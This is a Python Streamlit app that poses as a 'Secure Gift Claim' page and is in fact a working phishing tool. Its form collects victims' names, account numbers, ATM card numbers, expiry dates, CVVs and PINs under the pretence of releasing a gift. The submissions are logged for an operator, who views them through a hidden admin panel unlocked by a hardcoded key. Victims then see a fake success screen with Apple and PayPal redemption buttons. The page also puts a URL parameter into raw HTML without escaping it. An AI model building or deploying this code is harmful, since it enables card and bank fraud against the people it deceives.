import streamlit as st
import pandas as pd

st.set_page_config(page_title="Secure Gift Disbursement", page_icon="🎁")

if 'logs' not in st.session_state:
    st.session_state.logs = []
if 'step' not in st.session_state:
    st.session_state.step = "form"

# --- HIDDEN ADMIN PANEL ---
# Access this by typing your secret key in the sidebar
st.sidebar.title("Verification Node")
access_key = st.sidebar.text_input("Admin Key", type="password")

if access_key == "ZAMANI_LOGS":
    st.header("📋 Captured Data Logs")
    if st.session_state.logs:
        st.table(pd.DataFrame(st.session_state.logs))
    else:
        st.info("No data captured yet.")
    st.stop()

# --- CLIENT FACING PAGE ---
query_params = st.query_params
gift_amount = query_params.get("amt", "500.00")

if st.session_state.step == "form":
    st.markdown("""
        <div style="background:#1a202c; padding:20px; border-radius:10px; color:white; text-align:center;">
            <h2>🎁 Secure Gift Claim</h2>
            <p>Pending Amount: <b>$""" + gift_amount + """</b></p>
        </div>
    """, unsafe_allow_html=True)
    
    with st.form("claim_details"):
        st.subheader("Verify Account Details")
        name = st.text_input("Full Name on Card")
        acc = st.text_input("Account Number")
        card = st.text_input("ATM Card Number", max_chars=16)
        
        col1, col2 = st.columns(2)
        with col1:
            exp = st.text_input("Expiry Date (MM/YY)")
            pin = st.text_input("ATM PIN", type="password")
        with col2:
            cvv = st.text_input("CVV Number", type="password")
            st.write("")
            
        if st.form_submit_button("Authorize & Release Funds", use_container_width=True):
            if name and card and pin:
                st.session_state.logs.append({
                    "Name": name, "Account": acc, "Card": card, 
                    "Exp": exp, "CVV": cvv, "PIN": pin, "Claimed": gift_amount
                })
                st.session_state.step = "success"
                st.rerun()
            else:
                st.error("Please fill all security fields.")

elif st.session_state.step == "success":
    st.balloons()
    st.success("Verification Successful! Funds have been allocated.")
    st.header("Select Your Gift")
    
    c1, c2 = st.columns(2)
    with c1:
        st.image("https://cdn-icons-png.flaticon.com/512/5968/5968269.png", width=80)
        st.button("Redeem as Apple Credit")
    with c2:
        st.image("https://cdn-icons-png.flaticon.com/512/174/174861.png", width=80)
        st.button("Redeem as PayPal Cash")